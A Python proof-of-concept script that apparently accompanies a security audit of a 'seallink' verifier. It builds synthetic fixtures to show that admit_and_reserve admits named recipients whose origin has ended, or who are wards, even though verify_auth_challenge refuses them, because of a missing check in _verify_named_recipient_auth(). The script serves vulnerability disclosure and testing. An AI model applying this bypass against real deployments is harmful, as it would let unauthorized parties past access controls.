#!/usr/bin/env python3
"""
PoC 03 [HIGH]: Missing Universal Origin/Ward/End/0x0c-Recovery Gate in
  Tier1Verifier._verify_named_recipient_auth() (seallink_verifier.py:8811-8826)

Compare:
  - verify_auth_challenge() (L3044-3054): enforces _verify_rebound_pin(..., enforce_origin_if_bound=True, forbid_ward=True)
  - verify_auth_upgrade()   (L3195-3204): enforces _verify_rebound_pin(..., enforce_origin_if_bound=True, forbid_ward=True)
  - verify_owner_command()  (L3302-3311): enforces _verify_rebound_pin(..., enforce_origin_if_bound=True, forbid_ward=True)
  - verify_statement()      (L8570-8579): enforces _verify_rebound_pin(..., enforce_origin_if_bound=True, forbid_ward=True)
  - _verify_named_recipient_auth() (L8821-8826): ONLY checks `if r_nrec.get("_voluntary_rebinds"):`
    and omits BOTH `enforce_origin_if_bound=True` AND `forbid_ward=True`!

Result:
  - A named grant recipient (recipient.mode="name") whose origin is terminally
    SUBJECT_ENDED (seallink-end/1 spent status_seal) OR is a non-emancipated WARD
    (forbidden from autonomous sets.auth usage) is REFUSED by verify_auth_challenge(),
    yet ADMITTED by admit_and_reserve() (seallink-invocation/1) AND
    verify_session_open() (seallink-session-open/1)!
"""
from __future__ import annotations

import copy
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "tools"))

import build_refusal_matrix as rm
import seallink_ref as sl
import seallink_verifier as sv

GENESIS_MAIN = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"


def _h32(label: str) -> str:
    return sl.sha256(f"poc03:{label}".encode()).hex()


def _spk(pol: dict) -> str:
    return sl.compile_script_policy(pol)[0].hex()


def _build_recipient_scenario(mode: str) -> tuple[dict, dict, dict, dict, dict, str, dict]:
    fx = rm._base_invocation_fixture()
    chain = copy.deepcopy(fx["chain"])
    now = chain["now"]

    # Origin issuer id/civil-registry
    cr_own_pol = {"kind": "key", "pk": sl.compressed_pubkey(sl.deterministic_privkey("poc03-cr-own"))}
    cr_cred_sk = sl.deterministic_privkey("poc03-cr-cred")
    cr_cred_pk = sl.xonly_pubkey(cr_cred_sk)
    cr_reg = {"txid": _h32("cr-reg"), "vout": 0}
    cr_pin = {"name": "id/civil-registry", "owner_policy": cr_own_pol, "registration": cr_reg}
    chain["names"]["id/civil-registry"] = sv.make_name_history(
        "id/civil-registry", cr_reg, cr_own_pol, {"link": {"cred": cr_cred_pk}}, first_height=747000, update_height=747100
    )

    # Named recipient id/bob with sets.auth
    bob_own_pol = {"kind": "key", "pk": sl.compressed_pubkey(sl.deterministic_privkey("poc03-bob-own"))}
    bob_gr_sk = sl.deterministic_privkey("poc03-bob-gr")
    bob_auth_sk = sl.deterministic_ed25519_seed("poc03-bob-auth-ed")
    bob_auth_pk = sl.ed25519_pubkey(bob_auth_sk)
    bob_reg = {"txid": _h32(f"bob-reg-{mode}"), "vout": 0}

    sa_pol = {"kind": "key", "pk": sl.compressed_pubkey(sl.deterministic_privkey("poc03-sa"))}
    sa_tx = _h32(f"sa-tx-{mode}")
    chain["txs"][sa_tx] = {"confirmed_height": 749000, "outputs": {"0": {"script_pubkey_hex": _spk(sa_pol)}}}
    auth_head, auth_proofs = rm.make_salted_auth_set(
        "id/bob",
        [{"alg": "ed25519", "key": bob_auth_pk, "label": "bob-ed", "seal": {"script_policy": sa_pol, "txid": sa_tx, "vout": 0}}],
        salt_prefix=f"poc03-{mode}",
    )

    # Origin certificate for id/bob (either SUBJECT_ENDED or non-emancipated WARD)
    b_pol = {"kind": "key", "pk": sl.compressed_pubkey(sl.deterministic_privkey(f"poc03-{mode}-b"))}
    s_pol = {"kind": "key", "pk": sl.compressed_pubkey(sl.deterministic_privkey(f"poc03-{mode}-s"))}
    b_tx, s_tx = _h32(f"{mode}-b-tx"), _h32(f"{mode}-s-tx")
    chain["txs"][b_tx] = {"confirmed_height": 747200, "outputs": {"0": {"script_pubkey_hex": _spk(b_pol)}}}
    chain["txs"][s_tx] = {"confirmed_height": 747200, "outputs": {"0": {"script_pubkey_hex": _spk(s_pol)}}}

    origin_p: dict = {
        "binding_seal": {"script_policy": b_pol, "txid": b_tx, "vout": 0},
        "claims": {"intended_name": "id/bob", "intended_owner_policy": bob_own_pol},
        "genesis": GENESIS_MAIN,
        "issuer": {**cr_pin, "role_policy": {"m": 1, "pks": [cr_cred_pk]}},
        "name_recovery": {"mode": "none"},
        "network": "main",
        "origin_class": "agent",
        "request_sha256": _h32(f"{mode}-req"),
        "status_seal": {"script_policy": s_pol, "txid": s_tx, "vout": 0},
        "subject_initial_key": sl.xonly_pubkey(sl.deterministic_privkey(f"poc03-{mode}-subj")),
        "type": "seallink-origin/1",
    }
    if mode == "ward":
        disp_pk = sl.compressed_pubkey(sl.deterministic_privkey("poc03-disp"))
        arb_pk = sl.compressed_pubkey(sl.deterministic_privkey("poc03-arb"))
        chal_pk = sl.compressed_pubkey(sl.deterministic_privkey("poc03-chal"))
        both_pol = {"kind": "branch", "template": "both_of_2", "keys": sl.canonical_branch_pair(disp_pk, arb_pk)}
        r_tx, rec_tx, v1_tx = _h32("ward-r"), _h32("ward-rec"), _h32("ward-v1")
        for tid in (r_tx, rec_tx, v1_tx):
            chain["txs"][tid] = {"confirmed_height": 747200, "outputs": {"0": {"script_pubkey_hex": _spk(both_pol)}}}
        origin_p["name_recovery"] = {
            "arbiter_pk": arb_pk, "delay_blocks": 144, "disposer_pk": disp_pk,
            "mode": "dual_party_delayed", "recovery_seal": {"script_policy": both_pol, "txid": rec_tx, "vout": 0},
        }
        origin_p["guardian_policy"] = {
            "appointment_delay_blocks": 144, "arbiter_pk": arb_pk, "challenger_pk": chal_pk, "disposer_pk": disp_pk,
            "quorums": {k: {"den": 1, "min": 1, "num": 1} for k in ("routine_read", "effect_grant", "contract_assent", "custody_change")},
            "revision": 1, "revision_size": 1,
            "roster_seal": {"script_policy": both_pol, "txid": r_tx, "vout": 0},
            "slots": [{"initial_guardian_commitment": _h32("init-g"), "slot": 1, "vacant_utxo": {"txid": v1_tx, "vout": 0}}],
        }
    origin_env = sl.sign_envelope(origin_p, [cr_cred_sk])
    oid = sl.object_id(origin_p)
    o_tx = _h32(f"{mode}-o-tx")
    chain["txs"][o_tx] = {"confirmed_height": 747300, "opreturn_hex": sl.encode_opreturn(0x09, sl.content_addr(origin_env)).hex()}

    bob_man = rm.bind_sets_manifest(
        chain, "id/bob", bob_own_pol, bob_reg,
        auth_head=auth_head, extra_link={"grant": sl.xonly_pubkey(bob_gr_sk), "origin": oid},
    )
    nb1 = {
        "binding_mode": "initial", "genesis": GENESIS_MAIN, "name": "id/bob", "network": "main",
        "origin_id": oid, "owner_policy": bob_own_pol, "registration": bob_reg, "seq": 1, "type": "seallink-name-binding/1",
    }
    nb1_tx = _h32(f"{mode}-nb1")
    chain["txs"][nb1_tx] = {
        "confirmed_height": 748100,
        "inputs": [sv.make_segwit_input(b_tx, 0)],
        "opreturn_hex": sl.encode_opreturn(0x0c, sl.object_id(nb1)).hex(),
    }
    chain["txs"][b_tx]["outputs"]["0"]["spent_by_txid"] = nb1_tx
    chain.setdefault("registered_bindings", {})[f"{bob_reg['txid']}:{bob_reg['vout']}"] = oid

    ob_bob: dict = {"name_binding": nb1, "name_binding_txid": nb1_tx, "origin": origin_env, "origin_anchor_txid": o_tx}
    if mode == "ended":
        end_p = {
            "basis_sha256": _h32("end-basis"), "genesis": GENESIS_MAIN, "issued_at": now - 500,
            "issuer": {**cr_pin, "role_policy": {"m": 1, "pks": [cr_cred_pk]}}, "network": "main",
            "origin_id": oid, "reason": "dematerialization",
            "status_prev_outpoint": {"txid": s_tx, "vout": 0}, "type": "seallink-end/1",
        }
        end_env = sl.sign_envelope(end_p, [cr_cred_sk])
        end_tx = _h32("end-tx")
        chain["txs"][end_tx] = {
            "confirmed_height": 749100,
            "inputs": [sv.make_segwit_input(s_tx, 0)],
            "opreturn_hex": sl.encode_opreturn(0x09, sl.content_addr(end_env)).hex(),
        }
        chain["txs"][s_tx]["outputs"]["0"]["spent_by_txid"] = end_tx
        ob_bob["end_record"] = end_env
        ob_bob["end_anchor_txid"] = end_tx

    # Grant from id/alice to named recipient id/bob
    grant_p = copy.deepcopy(fx["bundle"]["grants"][0]["payload"])
    grant_p["recipient"] = {"mode": "name", "name": "id/bob", "owner_policy": bob_own_pol, "registration": bob_reg}
    grant_env = sl.sign_envelope(grant_p, [fx["_keys"]["alice_gr"]["sk"]])
    gid = sl.object_id(grant_p)
    iss_tx = fx["invocation"]["payload"]["proof_path"][0]["issuance_txid"]
    prep = {"genesis": GENESIS_MAIN, "grant_content_addr": sl.content_addr(grant_env), "grant_id": gid, "type": "seallink-issuance/1"}
    chain["txs"][iss_tx]["opreturn_hex"] = sl.encode_opreturn(0x01, sl.signing_digest(prep).hex()).hex()

    inv_p = copy.deepcopy(fx["invocation"]["payload"])
    inv_p["proof_path"] = [{"grant_id": gid, "issuance_txid": iss_tx}]
    inv_p["nonce"] = _h32(f"inv-n-{mode}")
    inv_env = sl.sign_envelope(inv_p, [bob_auth_sk], alg="ed25519")

    bundle = {
        "grants": [grant_env],
        "manifests": {sl.content_addr(fx["_alice_man"]): fx["_alice_man"], sl.content_addr(bob_man): bob_man},
        "recipient_auth_proof": auth_proofs[0],
        "recipient_manifest": bob_man,
        "recipient_origin_bundle": ob_bob,
        "origin_bundles_by_oid": {oid: ob_bob},
    }
    return fx, chain, inv_env, bundle, ob_bob, oid, {"cr_pin": cr_pin, "bob_auth_sk": bob_auth_sk, "bob_auth_pk": bob_auth_pk, "bob_man": bob_man, "auth_proof": auth_proofs[0]}


def main() -> None:
    for mode, expected_auth_refusal in [("ended", "SUBJECT_ENDED"), ("ward", "WARD_AUTONOMOUS_FORBIDDEN")]:
        fx, chain_raw, inv_env, bundle, ob_bob, oid, meta = _build_recipient_scenario(mode)
        verifier = sv.Tier1Verifier(
            pinned_network="main",
            pinned_genesis=GENESIS_MAIN,
            trusted_origin_issuer_pins=[meta["cr_pin"]],
        )
        chain = sv.ChainView(chain_raw)

        # Control: verify_auth_challenge properly REFUSES id/bob!
        n_auth = _h32(f"n-auth-{mode}")
        j_auth = sv.FencedJournal(journal_id=_h32(f"ja-{mode}"))
        j_auth.auth_nonces[n_auth] = {"expires_at": chain.now + 60, "issued_at": chain.now, "service_id": "mail.example.org", "used": False}
        ac_p = {
            "auth_alg": "ed25519", "auth_pubkey": meta["bob_auth_pk"], "expires_at": chain.now + 60,
            "genesis": GENESIS_MAIN, "issued_at": chain.now, "name": "id/bob", "network": "main",
            "nonce": n_auth, "service_id": "mail.example.org", "type": "seallink-auth-challenge/1",
        }
        ac_env = sl.sign_envelope(ac_p, [meta["bob_auth_sk"]], alg="ed25519")
        res_auth = verifier.verify_auth_challenge(
            ac_env, chain, j_auth, "mail.example.org",
            presented_manifests={sl.content_addr(meta["bob_man"]): meta["bob_man"]},
            auth_proof=meta["auth_proof"],
            origin_bundle=ob_bob,
        )
        print(f"\n[{mode}] Control verify_auth_challenge: verdict={res_auth.verdict}, refusal={res_auth.refusal_code}")
        assert res_auth.verdict == "REFUSE" and res_auth.refusal_code == expected_auth_refusal

        # EXPLOIT: admit_and_reserve ADMITS the exact same SUBJECT_ENDED / WARD named recipient!
        j_inv = sv.FencedJournal(journal_id=_h32(f"ji-{mode}"))
        res_inv = verifier.admit_and_reserve(
            inv_env, bundle, chain, j_inv, fx["executor_cfg"], actual_message_meta=fx["actual_message_meta"]
        )
        print(f"[{mode}] EXPLOIT admit_and_reserve (named recipient): verdict={res_inv.verdict}, refusal={res_inv.refusal_code}")
        assert res_inv.verdict == "ADMIT", f"Expected exploit ADMIT for {mode}, got {res_inv}"

    print("\nCONFIRMED HIGH: SUBJECT_ENDED and non-emancipated WARD named recipients bypass _verify_named_recipient_auth()!")


if __name__ == "__main__":
    main()
